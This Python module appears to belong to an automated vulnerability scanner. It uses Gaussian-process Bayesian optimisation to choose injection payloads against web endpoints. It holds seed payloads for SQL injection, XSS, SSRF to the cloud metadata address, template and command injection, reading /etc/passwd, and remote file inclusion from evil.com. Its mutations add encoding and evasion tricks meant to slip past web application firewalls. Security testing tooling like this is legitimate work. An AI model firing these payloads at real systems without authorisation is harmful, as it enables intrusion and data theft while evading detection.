"""
VEXT Brain - Bayesian Optimization for Intelligent Fuzzing (Layer 12)

Replaces brute-force payload fuzzing with Gaussian Process-guided
selection. For each endpoint being tested, maintains a GP surrogate
that models P(vuln | payload_features) and uses Expected Improvement
to select the next payload that maximizes information gain.

Key advantages over brute-force:
  - 5-15 probes to first vuln (vs ~50-100 brute-force)
  - ~10% redundant requests (vs ~70%)
  - Lower WAF detection risk (surgical, not noisy)
  - Automatic adaptation to WAF response surface

Dependencies:
  - scikit-learn (GaussianProcessRegressor) — already in base image
  - scipy (norm.cdf, norm.pdf) — already in base image
  - No PyTorch or ONNX needed

Usage:
    fuzzer = BayesianFuzzer(injection_type="sqli", endpoint="/api/search")
    payload = fuzzer.suggest_next_payload()
    # ... execute payload against target ...
    fuzzer.record_observation(payload, outcome_score=0.4)
    if fuzzer.should_stop():
        print("No more improvement expected — move to next endpoint")
"""

import logging
from dataclasses import dataclass, field
from typing import List, Dict, Any, Optional, Tuple

import numpy as np
from scipy.stats import norm

from ml.rl.response_features import compute_outcome_score

logger = logging.getLogger(__name__)


# ── Payload Feature Space ────────────────────────────────────────────────────

INJECTION_TYPES = [
    "sqli", "xss", "ssrf", "ssti", "cmdi", "lfi", "rfi",
]
INJECTION_TO_IDX = {t: i for i, t in enumerate(INJECTION_TYPES)}
NUM_INJECTION_TYPES = len(INJECTION_TYPES)

ENCODING_TYPES = [
    "none", "url", "double_url", "unicode", "hex", "base64",
]
ENCODING_TO_IDX = {t: i for i, t in enumerate(ENCODING_TYPES)}
NUM_ENCODING_TYPES = len(ENCODING_TYPES)

EVASION_TYPES = [
    "none", "case_swap", "comment_split", "concat", "char_code",
]
EVASION_TO_IDX = {t: i for i, t in enumerate(EVASION_TYPES)}
NUM_EVASION_TYPES = len(EVASION_TYPES)

PAYLOAD_FEATURE_DIM = (
    NUM_INJECTION_TYPES +   # 7: injection type one-hot
    NUM_ENCODING_TYPES +    # 6: encoding one-hot
    NUM_EVASION_TYPES +     # 5: evasion one-hot
    4 +                     # length bucket one-hot
    1 +                     # waf_bypass flag
    1                       # char class diversity
)
# = 7 + 6 + 5 + 4 + 1 + 1 = 24


# ── Payload Encoding ─────────────────────────────────────────────────────────

def encode_payload(payload: Dict[str, Any]) -> np.ndarray:
    """
    Encode a payload configuration into a 24-dim feature vector.

    Args:
        payload: Dict with keys:
            - injection_type: str (sqli, xss, ssrf, etc.)
            - encoding: str (none, url, double_url, etc.)
            - evasion: str (none, case_swap, comment_split, etc.)
            - value: str (the actual payload string)
            - waf_bypass: bool (is this a WAF bypass attempt?)

    Returns:
        np.ndarray of shape (24,)
    """
    features = np.zeros(PAYLOAD_FEATURE_DIM, dtype=np.float32)
    offset = 0

    # Injection type one-hot (7)
    inj_type = payload.get("injection_type", "sqli")
    idx = INJECTION_TO_IDX.get(inj_type, 0)
    features[offset + idx] = 1.0
    offset += NUM_INJECTION_TYPES

    # Encoding one-hot (6)
    enc = payload.get("encoding", "none")
    idx = ENCODING_TO_IDX.get(enc, 0)
    features[offset + idx] = 1.0
    offset += NUM_ENCODING_TYPES

    # Evasion one-hot (5)
    ev = payload.get("evasion", "none")
    idx = EVASION_TO_IDX.get(ev, 0)
    features[offset + idx] = 1.0
    offset += NUM_EVASION_TYPES

    # Length bucket one-hot (4): [0-49, 50-99, 100-199, 200+]
    value = payload.get("value", "")
    length = len(value)
    bucket = min(3, length // 50)
    features[offset + bucket] = 1.0
    offset += 4

    # WAF bypass flag (1)
    features[offset] = 1.0 if payload.get("waf_bypass", False) else 0.0
    offset += 1

    # Char class diversity (1): unique chars / total chars
    if value:
        features[offset] = len(set(value)) / max(len(value), 1)
    offset += 1

    return features


# ── Payload Generation ────────────────────────────────────────────────────────

# Seed payloads by injection type (starting points for mutation)
_SEED_PAYLOADS: Dict[str, List[Dict[str, Any]]] = {
    "sqli": [
        {"value": "' OR 1=1--", "encoding": "none", "evasion": "none"},
        {"value": "1' UNION SELECT NULL--", "encoding": "none", "evasion": "none"},
        {"value": "1 AND 1=1", "encoding": "none", "evasion": "none"},
        {"value": "' OR ''='", "encoding": "none", "evasion": "none"},
        {"value": "1' AND SLEEP(5)--", "encoding": "none", "evasion": "none"},
        {"value": "%27%20OR%201%3D1--", "encoding": "url", "evasion": "none"},
        {"value": "' /*!UNION*/ /*!SELECT*/ NULL--", "encoding": "none", "evasion": "comment_split"},
        {"value": "' oR 1=1--", "encoding": "none", "evasion": "case_swap"},
    ],
    "xss": [
        {"value": "<script>alert(1)</script>", "encoding": "none", "evasion": "none"},
        {"value": '"><img src=x onerror=alert(1)>', "encoding": "none", "evasion": "none"},
        {"value": "javascript:alert(1)", "encoding": "none", "evasion": "none"},
        {"value": "<svg onload=alert(1)>", "encoding": "none", "evasion": "none"},
        {"value": "%3Cscript%3Ealert(1)%3C/script%3E", "encoding": "url", "evasion": "none"},
        {"value": "<ScRiPt>alert(1)</ScRiPt>", "encoding": "none", "evasion": "case_swap"},
    ],
    "ssrf": [
        {"value": "http://127.0.0.1", "encoding": "none", "evasion": "none"},
        {"value": "http://169.254.169.254/latest/meta-data/", "encoding": "none", "evasion": "none"},
        {"value": "http://0x7f000001", "encoding": "hex", "evasion": "none"},
        {"value": "http://[::1]", "encoding": "none", "evasion": "none"},
        {"value": "http://127.1", "encoding": "none", "evasion": "none"},
    ],
    "ssti": [
        {"value": "{{7*7}}", "encoding": "none", "evasion": "none"},
        {"value": "${7*7}", "encoding": "none", "evasion": "none"},
        {"value": "<%= 7*7 %>", "encoding": "none", "evasion": "none"},
        {"value": "#{7*7}", "encoding": "none", "evasion": "none"},
        {"value": "{{config}}", "encoding": "none", "evasion": "none"},
    ],
    "cmdi": [
        {"value": "; id", "encoding": "none", "evasion": "none"},
        {"value": "| id", "encoding": "none", "evasion": "none"},
        {"value": "`id`", "encoding": "none", "evasion": "none"},
        {"value": "$(id)", "encoding": "none", "evasion": "none"},
        {"value": "%3B%20id", "encoding": "url", "evasion": "none"},
    ],
    "lfi": [
        {"value": "../../etc/passwd", "encoding": "none", "evasion": "none"},
        {"value": "....//....//etc/passwd", "encoding": "none", "evasion": "none"},
        {"value": "/etc/passwd%00", "encoding": "none", "evasion": "none"},
        {"value": "..%2f..%2fetc%2fpasswd", "encoding": "url", "evasion": "none"},
    ],
    "rfi": [
        {"value": "http://evil.com/shell.txt", "encoding": "none", "evasion": "none"},
        {"value": "//evil.com/shell.txt", "encoding": "none", "evasion": "none"},
    ],
}


def _mutate_payload(
    payload: Dict[str, Any],
    injection_type: str,
    rng: np.random.Generator,
) -> Dict[str, Any]:
    """
    Mutate a payload by changing one dimension.

    Mutation strategies (picked randomly):
      1. Change encoding
      2. Change evasion technique
      3. Toggle WAF bypass flag
      4. Modify payload value (add/remove characters)
    """
    mutated = dict(payload)
    mutated["injection_type"] = injection_type
    strategy = rng.integers(4)

    if strategy == 0:
        # Change encoding
        mutated["encoding"] = rng.choice(ENCODING_TYPES)
    elif strategy == 1:
        # Change evasion
        mutated["evasion"] = rng.choice(EVASION_TYPES)
    elif strategy == 2:
        # Toggle WAF bypass
        mutated["waf_bypass"] = not mutated.get("waf_bypass", False)
    elif strategy == 3:
        # Modify value: insert random character or remove one
        value = mutated.get("value", "")
        if value and rng.random() < 0.5 and len(value) > 3:
            # Remove random character
            pos = rng.integers(len(value))
            value = value[:pos] + value[pos + 1:]
        else:
            # Insert random special character
            chars = "'\";|`${}()[]<>%&#+*/\\@!"
            pos = rng.integers(max(len(value), 1))
            char = chars[rng.integers(len(chars))]
            value = value[:pos] + char + value[pos:]
        mutated["value"] = value

    return mutated


def _generate_candidates(
    injection_type: str,
    best_payload: Optional[Dict[str, Any]],
    successful_payloads: List[Dict[str, Any]],
    n: int,
    rng: np.random.Generator,
) -> List[Dict[str, Any]]:
    """
    Generate candidate payloads via mutation + random sampling.

    Strategy mix:
      - 30% mutations of best payload
      - 30% mutations of recent successful payloads
      - 40% random from seed pool + Latin Hypercube
    """
    candidates = []
    seeds = _SEED_PAYLOADS.get(injection_type, _SEED_PAYLOADS.get("sqli", []))

    # 30% mutations of best
    if best_payload:
        for _ in range(int(n * 0.3)):
            candidates.append(_mutate_payload(best_payload, injection_type, rng))

    # 30% mutations of successful payloads
    for p in successful_payloads[-10:]:
        for _ in range(max(1, int(n * 0.3) // max(len(successful_payloads[-10:]), 1))):
            candidates.append(_mutate_payload(p, injection_type, rng))

    # Fill remaining with seeds + random mutations of seeds
    while len(candidates) < n:
        seed = seeds[rng.integers(len(seeds))] if seeds else {
            "value": "",
            "encoding": rng.choice(ENCODING_TYPES),
            "evasion": rng.choice(EVASION_TYPES),
        }
        if rng.random() < 0.5:
            candidates.append(_mutate_payload(seed, injection_type, rng))
        else:
            # Direct seed with injection_type tag
            c = dict(seed)
            c["injection_type"] = injection_type
            candidates.append(c)

    return candidates[:n]


# ── Bayesian Fuzzer ──────────────────────────────────────────────────────────

class BayesianFuzzer:
    """
    Gaussian Process-based intelligent fuzzing for a single endpoint.

    Maintains a GP surrogate that models the relationship between
    payload features and outcome scores, then uses Expected Improvement
    to select the most informative next payload.

    Lifecycle:
      1. Created when Operator selects fuzzing tool for an endpoint
      2. suggest_next_payload() called before each fuzzing action
      3. record_observation() called after each action with outcome
      4. should_stop() checked after each action to know when to move on
      5. Destroyed when moving to next endpoint or run ends

    No ONNX or PyTorch — pure scikit-learn + numpy.
    """

    def __init__(
        self,
        injection_type: str = "sqli",
        endpoint: str = "",
        exploration_weight: float = 0.01,
        min_observations: int = 3,
        max_observations: int = 100,
        n_candidates: int = 500,
        seed: int = 42,
    ):
        """
        Args:
            injection_type: Type of injection being tested
            endpoint: Target endpoint URL
            exploration_weight: xi parameter for EI (higher = more exploration)
            min_observations: Min observations before GP fitting
            max_observations: Max observations before auto-stopping
            n_candidates: Number of candidate payloads per suggestion
            seed: Random seed
        """
        self.injection_type = injection_type
        self.endpoint = endpoint
        self.exploration_weight = exploration_weight
        self.min_observations = min_observations
        self.max_observations = max_observations
        self.n_candidates = n_candidates

        self._rng = np.random.default_rng(seed)
        self._gp = None
        self._gp_fitted = False

        # Observation history
        self._X: List[np.ndarray] = []  # payload features
        self._y: List[float] = []        # outcome scores
        self._payloads: List[Dict[str, Any]] = []  # raw payloads (for mutation)

        # Best so far
        self.best_score: float = 0.0
        self.best_payload: Optional[Dict[str, Any]] = None

        # Successful payloads (score > 0.3)
        self._successful: List[Dict[str, Any]] = []

    def _init_gp(self):
        """Initialize Gaussian Process with Matern kernel."""
        from sklearn.gaussian_process import GaussianProcessRegressor
        from sklearn.gaussian_process.kernels import Matern, WhiteKernel

        kernel = Matern(nu=2.5, length_scale=1.0, length_scale_bounds=(0.1, 10.0))
        kernel += WhiteKernel(noise_level=0.1, noise_level_bounds=(1e-5, 1.0))

        self._gp = GaussianProcessRegressor(
            kernel=kernel,
            alpha=0.0,  # noise modeled by WhiteKernel
            normalize_y=True,
            n_restarts_optimizer=3,
        )

    def suggest_next_payload(self) -> Dict[str, Any]:
        """
        Suggest the next payload to try based on Expected Improvement.

        Returns:
            Payload dict with injection_type, encoding, evasion, value, waf_bypass
        """
        # Not enough data for GP — use seed payloads
        if len(self._X) < self.min_observations:
            seeds = _SEED_PAYLOADS.get(
                self.injection_type,
                _SEED_PAYLOADS.get("sqli", []),
            )
            if len(self._X) < len(seeds):
                payload = dict(seeds[len(self._X)])
                payload["injection_type"] = self.injection_type
                return payload
            else:
                # Mutate a random seed
                seed = seeds[self._rng.integers(len(seeds))] if seeds else {
                    "value": "", "encoding": "none", "evasion": "none",
                }
                return _mutate_payload(seed, self.injection_type, self._rng)

        # Fit GP on observations
        if self._gp is None:
            self._init_gp()

        X = np.array(self._X)
        y = np.array(self._y)

        try:
            self._gp.fit(X, y)
            self._gp_fitted = True
        except Exception as e:
            logger.warning(f"GP fit failed: {e}, falling back to random mutation")
            if self.best_payload:
                return _mutate_payload(self.best_payload, self.injection_type, self._rng)
            return self._random_payload()

        # Generate candidates
        candidates = _generate_candidates(
            self.injection_type,
            self.best_payload,
            self._successful,
            self.n_candidates,
            self._rng,
        )

        # Encode candidates
        candidate_features = np.array(
            [encode_payload(c) for c in candidates],
            dtype=np.float32,
        )

        # Compute Expected Improvement
        ei_values = self._expected_improvement(candidate_features)

        # Select best candidate by EI
        best_idx = np.argmax(ei_values)
        return candidates[best_idx]

    def _expected_improvement(self, X: np.ndarray) -> np.ndarray:
        """
        Compute Expected Improvement for candidate points.

        EI(x) = (mu(x) - f_best - xi) * Phi(Z) + sigma(x) * phi(Z)
        where Z = (mu(x) - f_best - xi) / sigma(x)
        """
        mu, sigma = self._gp.predict(X, return_std=True)

        with np.errstate(divide="warn"):
            improvement = mu - self.best_score - self.exploration_weight
            Z = improvement / (sigma + 1e-8)
            ei = improvement * norm.cdf(Z) + sigma * norm.pdf(Z)
            ei[sigma < 1e-8] = 0.0  # no improvement if no uncertainty

        return ei

    def record_observation(
        self,
        payload: Dict[str, Any],
        outcome_score: float,
    ):
        """
        Record a (payload, outcome) observation.

        Args:
            payload: The payload that was tested
            outcome_score: Scalar in [0, 1] from compute_outcome_score()
        """
        features = encode_payload(payload)
        self._X.append(features)
        self._y.append(outcome_score)
        self._payloads.append(payload)

        if outcome_score > self.best_score:
            self.best_score = outcome_score
            self.best_payload = payload

        if outcome_score > 0.3:
            self._successful.append(payload)

        logger.debug(
            f"BO observation #{len(self._X)}: "
            f"score={outcome_score:.2f}, best={self.best_score:.2f}, "
            f"type={payload.get('injection_type')}, "
            f"encoding={payload.get('encoding')}"
        )

    def should_stop(self) -> bool:
        """
        Check if fuzzing this endpoint should stop.

        Stops when:
          1. Found a confirmed vulnerability (score >= 0.8)
          2. Max observations reached
          3. Expected Improvement is negligible (< 0.01)
        """
        # Found vuln
        if self.best_score >= 0.8:
            logger.info(f"BO stopping: found vulnerability (score={self.best_score:.2f})")
            return True

        # Max observations
        if len(self._X) >= self.max_observations:
            logger.info(f"BO stopping: max observations ({self.max_observations})")
            return True

        # Not enough data to assess EI
        if len(self._X) < self.min_observations + 2:
            return False

        # Check max EI across candidates
        if not self._gp_fitted:
            return False

        try:
            candidates = _generate_candidates(
                self.injection_type,
                self.best_payload,
                self._successful,
                200,
                self._rng,
            )
            candidate_features = np.array(
                [encode_payload(c) for c in candidates],
                dtype=np.float32,
            )
            ei = self._expected_improvement(candidate_features)
            max_ei = np.max(ei)

            if max_ei < 0.01:
                logger.info(f"BO stopping: negligible EI ({max_ei:.4f})")
                return True
        except Exception as e:
            logger.warning(f"EI check failed: {e}")

        return False

    def _random_payload(self) -> Dict[str, Any]:
        """Generate a random payload as fallback."""
        return {
            "injection_type": self.injection_type,
            "encoding": self._rng.choice(ENCODING_TYPES),
            "evasion": self._rng.choice(EVASION_TYPES),
            "value": "",
            "waf_bypass": bool(self._rng.random() > 0.5),
        }

    @property
    def n_observations(self) -> int:
        return len(self._X)

    def get_stats(self) -> Dict[str, Any]:
        """Get fuzzing statistics for logging/dashboard."""
        return {
            "endpoint": self.endpoint,
            "injection_type": self.injection_type,
            "n_observations": self.n_observations,
            "best_score": self.best_score,
            "n_successful": len(self._successful),
            "gp_fitted": self._gp_fitted,
        }


# ── Warm-Start from Historical Data ──────────────────────────────────────────

class BOWarmStart:
    """
    Transfer GP prior from similar historical endpoints.

    Loads a FAISS index of (endpoint_context, payload_features, outcome)
    and initializes a BayesianFuzzer with observations from K most
    similar historical endpoints.

    This makes the GP start with a useful prior instead of exploring
    from scratch — critical for efficient fuzzing.
    """

    def __init__(self, index_path: str, similarity_threshold: float = 0.5):
        """
        Args:
            index_path: Path to warm-start FAISS index
            similarity_threshold: Minimum similarity to include historical obs
        """
        try:
            import faiss
        except ImportError:
            raise ImportError("faiss-cpu required: pip install faiss-cpu")
        import json

        self._index = faiss.read_index(index_path)
        meta_path = index_path + ".meta"
        with open(meta_path, "r") as f:
            self._metadata = json.load(f)
        self._threshold = similarity_threshold

        logger.info(f"Loaded BO warm-start index: {self._index.ntotal} entries")

    def warm_start(
        self,
        fuzzer: BayesianFuzzer,
        endpoint_embedding: np.ndarray,
        k: int = 10,
    ):
        """
        Initialize a BayesianFuzzer with historical observations.

        Args:
            fuzzer: BayesianFuzzer to warm-start
            endpoint_embedding: 64-dim or 128-dim endpoint context embedding
            k: Number of similar endpoints to retrieve
        """
        query = endpoint_embedding.reshape(1, -1).astype(np.float32)
        distances, indices = self._index.search(query, k)

        n_added = 0
        for dist, idx in zip(distances[0], indices[0]):
            if idx == -1:
                continue

            # Convert L2 distance to similarity
            similarity = max(0.0, 1.0 - dist / 2.0)
            if similarity < self._threshold:
                break

            meta = self._metadata[idx]
            payload_features = np.array(meta["payload_features"], dtype=np.float32)
            outcome = meta["outcome"] * similarity  # discount by distance

            fuzzer._X.append(payload_features)
            fuzzer._y.append(outcome)
            fuzzer._payloads.append(meta.get("payload", {}))

            if outcome > fuzzer.best_score:
                fuzzer.best_score = outcome
                fuzzer.best_payload = meta.get("payload")

            n_added += 1

        logger.info(f"Warm-started BO with {n_added} historical observations "
                    f"(best_score={fuzzer.best_score:.2f})")


# ── Fuzzing Tool Integration ─────────────────────────────────────────────────

# Tools that should trigger Bayesian optimization
BO_FUZZING_TOOLS = frozenset({
    "vuln.sqli", "vuln.xss", "vuln.ssrf", "vuln.ssti",
    "vuln.cmdi", "vuln.lfi", "vuln.rfi", "vuln.crlf",
})

# Map tool command_id to injection type
TOOL_TO_INJECTION_TYPE: Dict[str, str] = {
    "vuln.sqli": "sqli",
    "vuln.xss": "xss",
    "vuln.ssrf": "ssrf",
    "vuln.ssti": "ssti",
    "vuln.cmdi": "cmdi",
    "vuln.lfi": "lfi",
    "vuln.rfi": "rfi",
    "vuln.crlf": "xss",  # CRLF uses similar payload space to XSS
}


def should_use_bo(command_id: str) -> bool:
    """Check if a tool command should use Bayesian optimization."""
    return command_id in BO_FUZZING_TOOLS


def get_injection_type(command_id: str) -> str:
    """Get injection type for a fuzzing tool command."""
    return TOOL_TO_INJECTION_TYPE.get(command_id, "sqli")
